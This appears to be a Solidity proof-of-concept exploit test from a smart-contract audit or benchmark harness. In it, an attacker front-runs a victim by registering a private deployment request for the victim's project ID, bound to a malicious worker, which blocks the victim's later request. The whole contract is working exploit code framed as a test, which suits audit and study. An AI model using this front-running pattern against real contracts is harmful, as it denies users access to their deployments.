// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L09_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    address constant MALICIOUS_WORKER = address(0xDEAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 projectIdA = keccak256("victim-project-A");
        bytes32 projectIdB = keccak256("victim-project-B");

        // Before: victim legitimately creates a deployment request for a fresh projectIdA
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "victimCreateDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectIdA,
                "base64ProposalA",
                "https://server.example"
            )
        );
        assertTrue(okBefore, "legit operation before attack should succeed");

        // Attacker front-runs and poisons projectIdB with a private request to a malicious worker
        vm.prank(ATTACKER);
        bytes32 poisonedRequest = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectIdB,
            "base64ProposalB",
            MALICIOUS_WORKER,
            "https://server.example"
        );
        assertTrue(poisonedRequest != bytes32(0), "attacker poison call should succeed");

        // Confirm the poisoned request is bound to the malicious worker in Pickup status
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(poisonedRequest);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "poisoned request should be Pickup");
        assertEq(worker, MALICIOUS_WORKER, "poisoned request should be assigned to malicious worker");

        // After: victim's fresh legitimate request for projectIdB must now revert (locked)
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "victimCreateDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequest.selector,
                projectIdB,
                "base64ProposalB",
                "https://server.example"
            )
        );
        assertFalse(okAfter, "poisoned projectId should block victim's fresh request");
    }
}

